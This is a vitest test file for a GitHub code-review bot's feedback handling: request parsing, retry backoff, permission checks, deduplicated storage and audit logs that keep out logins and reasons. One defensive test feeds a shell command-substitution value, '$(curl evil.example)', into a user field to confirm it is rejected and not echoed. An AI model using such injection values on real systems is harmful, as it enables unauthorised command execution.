import { describe, expect, it } from 'vitest';
import { ConfigError } from '@codewarden/core';
import type { AuditRecord, FeedbackEntry } from '@codewarden/db';
import { feedbackDispatchInputs, type FeedbackRequest } from '@codewarden/github-app';
import type { FeedbackActivities, ReactionActivities } from './feedback-contract.js';
import { createFeedbackActivities, type FeedbackRecorder } from './feedback.js';
import {
  FEEDBACK_ONCE_RETRIES,
  parseFeedbackOnceRequest,
  REACTIONS_ONCE_RETRIES,
  runFeedbackOnce,
  runReactionsOnce,
} from './feedback-once.js';
import type { GitHubApi } from './github.js';
import { createReactionActivities } from './reactions.js';
import { findingMarker, findingMetaMarker } from './review-render.js';

const BOT = 'codewarden-review[bot]';
const FINDING = 'c'.repeat(32);
const COMMIT = 'd'.repeat(40);
const REASON = 'reason-marker-never-logged';

const request: FeedbackRequest = {
  deliveryId: '0a1b2c3d-0000-11ef-8000-000000000003',
  installationId: 99,
  repositoryId: 42,
  repositoryFullName: 'octo-org/demo-repo',
  pullNumber: 7,
  commentId: 5001,
  inReplyToId: 4001,
  userId: 77,
  userLogin: 'reviewer-1',
  signal: 'tp',
  reason: REASON,
};

/** A log that records what was written, to check that no login or reason reaches it. */
function recordingLog() {
  const lines: string[] = [];
  return {
    lines,
    log: {
      warn: (fields: object, message: string) => lines.push(JSON.stringify({ fields, message })),
    },
  };
}

const named = (name: string): Error => Object.assign(new Error(name), { name });

const recordWaits = (waits: number[]) => (ms: number) => {
  waits.push(ms);
  return Promise.resolve();
};

describe('parseFeedbackOnceRequest', () => {
  it('reads the inputs written by feedback.yml, or a feedback request', () => {
    expect(parseFeedbackOnceRequest(JSON.stringify(feedbackDispatchInputs(request)))).toEqual(
      request,
    );
    expect(parseFeedbackOnceRequest(JSON.stringify(request))).toEqual(request);
  });

  it('refuses invalid requests with field names only', () => {
    const hostile = '$(curl evil.example)';
    const inputs = { ...feedbackDispatchInputs(request), user: hostile };
    try {
      parseFeedbackOnceRequest(JSON.stringify(inputs));
      expect.unreachable('expected a ConfigError');
    } catch (error) {
      expect(error).toBeInstanceOf(ConfigError);
      expect(String(error)).toContain('request.user');
      expect(String(error)).not.toContain(hostile);
    }
    const reasonWithNewline = { ...feedbackDispatchInputs(request), reason: `a\n${REASON}` };
    expect(() => parseFeedbackOnceRequest(JSON.stringify(reasonWithNewline))).toThrow(
      'request.reason',
    );
    expect(() => parseFeedbackOnceRequest('not json')).toThrow(ConfigError);
    expect(() => parseFeedbackOnceRequest('{}')).toThrow(ConfigError);
  });
});

describe('runFeedbackOnce with a fake activity', () => {
  it('returns the outcome, retrying with the workflow’s attempt count and waits', async () => {
    let calls = 0;
    const activities: FeedbackActivities = {
      recordFeedback: () => {
        calls += 1;
        return calls < 3 ? Promise.reject(named('HttpError')) : Promise.resolve('recorded');
      },
    };
    const waits: number[] = [];
    const { log, lines } = recordingLog();
    expect(await runFeedbackOnce(request, { activities, log, sleep: recordWaits(waits) })).toBe(
      'recorded',
    );
    expect(waits).toEqual([5_000, 10_000]);
    expect(lines).toHaveLength(2);
    expect(lines.join('')).toContain('"commentId":5001');
    expect(lines.join('')).not.toContain(REASON);
    expect(lines.join('')).not.toContain('reviewer-1');
  });

  it('gives up after the workflow’s attempts, and at once on a non-retryable error', async () => {
    let calls = 0;
    const failing: FeedbackActivities = {
      recordFeedback: () => {
        calls += 1;
        return Promise.reject(named('HttpError'));
      },
    };
    const waits: number[] = [];
    await expect(
      runFeedbackOnce(request, {
        activities: failing,
        log: recordingLog().log,
        sleep: recordWaits(waits),
      }),
    ).rejects.toThrow('HttpError');
    expect(calls).toBe(FEEDBACK_ONCE_RETRIES.attempts);
    expect(waits).toEqual([5_000, 10_000, 20_000, 40_000, 80_000]);

    const misconfigured: FeedbackActivities = {
      recordFeedback: () => Promise.reject(new ConfigError(['GITHUB_APP_ID: required'])),
    };
    const none: number[] = [];
    await expect(
      runFeedbackOnce(request, {
        activities: misconfigured,
        log: recordingLog().log,
        sleep: recordWaits(none),
      }),
    ).rejects.toBeInstanceOf(ConfigError);
    expect(none).toEqual([]);
  });
});

/** GitHub as `recordFeedback` sees it: the bot's finding comment and a writer's permission. */
function fakeGitHub(options: { permission?: string; failFirstPermission?: boolean } = {}) {
  const calls: { route: string; params: Readonly<Record<string, unknown>> }[] = [];
  let permissionCalls = 0;
  const api: GitHubApi = {
    request(route, params) {
      calls.push({ route, params });
      if (route === 'GET /repos/{owner}/{repo}/pulls/comments/{comment_id}') {
        return Promise.resolve({
          status: 200,
          data: {
            id: 4001,
            body: `finding ${findingMarker(FINDING)}${findingMetaMarker({ tool: 'semgrep', ruleId: 'rule-a', model: undefined })}`,
            user: { login: BOT },
            commit_id: COMMIT,
          },
        });
      }
      if (route === 'GET /repos/{owner}/{repo}/collaborators/{username}/permission') {
        permissionCalls += 1;
        if (options.failFirstPermission === true && permissionCalls === 1) {
          return Promise.reject(Object.assign(new Error('HTTP 502'), { status: 502 }));
        }
        const permission = options.permission ?? 'write';
        return Promise.resolve({
          status: 200,
          data: { permission, role_name: permission, user: { id: 77 } },
        });
      }
      if (route === 'POST /repos/{owner}/{repo}/pulls/comments/{comment_id}/reactions') {
        return Promise.resolve({ status: 201, data: {} });
      }
      return Promise.reject(new Error(`unexpected route ${route}`));
    },
  };
  return { api, calls };
}

function memoryStore() {
  const stored: FeedbackEntry[] = [];
  const store: FeedbackRecorder = {
    record(entry) {
      const duplicate = stored.some(
        (row) => row.source === entry.source && row.githubCommentId === entry.githubCommentId,
      );
      if (!duplicate) stored.push(entry);
      return Promise.resolve(duplicate ? 'duplicate' : 'recorded');
    },
  };
  return { store, stored };
}

describe('feedback:once end to end with fakes (dispatch inputs to stored row)', () => {
  function run(options: Parameters<typeof fakeGitHub>[0] = {}) {
    const github = fakeGitHub(options);
    const { store, stored } = memoryStore();
    const audited: AuditRecord[] = [];
    const activities = createFeedbackActivities({
      github: { api: () => github.api, appSlug: () => Promise.resolve('codewarden-review') },
      store,
      audit: {
        record: (entry) => {
          audited.push(entry);
          return Promise.resolve();
        },
      },
    });
    const parsed = parseFeedbackOnceRequest(JSON.stringify(feedbackDispatchInputs(request)));
    const { log, lines } = recordingLog();
    const once = () => runFeedbackOnce(parsed, { activities, log, sleep: () => Promise.resolve() });
    return { once, calls: github.calls, stored, audited, lines };
  }

  it('stores a writer’s verdict once, reacts +1 and audits IDs only; a second run is a duplicate', async () => {
    const { once, calls, stored, audited, lines } = run({ failFirstPermission: true });
    expect(await once()).toBe('recorded');
    expect(stored).toEqual([
      expect.objectContaining({
        findingKey: FINDING,
        githubRepoId: 42,
        prNumber: 7,
        commitSha: COMMIT,
        githubUserId: 77,
        signal: 'tp',
        reason: REASON,
        source: 'reply',
        githubCommentId: 5001,
        ruleId: 'rule-a',
      }),
    ]);
    expect(calls.filter((call) => call.route.startsWith('POST'))).toEqual([
      {
        route: 'POST /repos/{owner}/{repo}/pulls/comments/{comment_id}/reactions',
        params: { owner: 'octo-org', repo: 'demo-repo', comment_id: 5001, content: '+1' },
      },
    ]);
    expect(audited.map((entry) => entry.action)).toEqual([
      'feedback.recorded',
      'feedback.acknowledged',
    ]);
    expect(audited.every((entry) => entry.requestId === request.deliveryId)).toBe(true);
    expect(await once()).toBe('duplicate');
    expect(stored).toHaveLength(1);
    const visible = JSON.stringify({ audited, lines });
    expect(visible).not.toContain(REASON);
    expect(visible).not.toContain('reviewer-1');
  });

  it('records nothing and answers nothing for a reader', async () => {
    const { once, calls, stored, audited } = run({ permission: 'read' });
    expect(await once()).toBe('not-permitted');
    expect(stored).toEqual([]);
    expect(calls.filter((call) => call.route.startsWith('POST'))).toEqual([]);
    expect(audited.map((entry) => entry.action)).toEqual(['feedback.rejected']);
  });
});

describe('runReactionsOnce', () => {
  it('returns the poll’s counts, retrying with the workflow’s attempt count', async () => {
    let calls = 0;
    const activities: ReactionActivities = {
      pollFeedbackReactions: () => {
        calls += 1;
        return calls < 2
          ? Promise.reject(named('HttpError'))
          : Promise.resolve({ pullRequests: 1, comments: 2, recorded: 1 });
      },
    };
    const waits: number[] = [];
    expect(
      await runReactionsOnce({ activities, log: recordingLog().log, sleep: recordWaits(waits) }),
    ).toEqual({ pullRequests: 1, comments: 2, recorded: 1 });
    expect(waits).toEqual([60_000]);

    const failing: ReactionActivities = {
      pollFeedbackReactions: () => Promise.reject(named('HttpError')),
    };
    const failedWaits: number[] = [];
    await expect(
      runReactionsOnce({
        activities: failing,
        log: recordingLog().log,
        sleep: recordWaits(failedWaits),
      }),
    ).rejects.toThrow('HttpError');
    expect(failedWaits).toHaveLength(REACTIONS_ONCE_RETRIES.attempts - 1);
  });

  it('polls once through the real activity with fakes, storing a writer’s reaction once', async () => {
    const { store, stored } = memoryStore();
    const api: GitHubApi = {
      request(route) {
        if (route === 'GET /repos/{owner}/{repo}/pulls/{pull_number}/comments') {
          return Promise.resolve({
            status: 200,
            data: [
              { id: 4001, body: findingMarker(FINDING), user: { login: BOT }, commit_id: COMMIT },
            ],
          });
        }
        if (route === 'GET /repos/{owner}/{repo}') {
          return Promise.resolve({ status: 200, data: { id: 42 } });
        }
        if (route === 'GET /repos/{owner}/{repo}/pulls/comments/{comment_id}/reactions') {
          return Promise.resolve({
            status: 200,
            data: [
              { id: 9001, content: '-1', user: { id: 77, login: 'reviewer-1', type: 'User' } },
            ],
          });
        }
        if (route === 'GET /repos/{owner}/{repo}/collaborators/{username}/permission') {
          return Promise.resolve({
            status: 200,
            data: { permission: 'admin', role_name: 'admin', user: { id: 77 } },
          });
        }
        return Promise.reject(new Error(`unexpected route ${route}`));
      },
    };
    const activities = createReactionActivities({
      github: { api: () => api, appSlug: () => Promise.resolve('codewarden-review') },
      reviewedPullRequests: () =>
        Promise.resolve([
          { installationId: 99, repositoryFullName: 'octo-org/demo-repo', pullNumber: 7 },
        ]),
      store,
    });
    const deps = { activities, log: recordingLog().log, sleep: () => Promise.resolve() };
    expect(await runReactionsOnce(deps)).toEqual({ pullRequests: 1, comments: 1, recorded: 1 });
    expect(await runReactionsOnce(deps)).toEqual({ pullRequests: 1, comments: 1, recorded: 0 });
    expect(stored).toEqual([
      expect.objectContaining({ signal: 'down', source: 'reaction', githubCommentId: 9001 }),
    ]);
  });
});
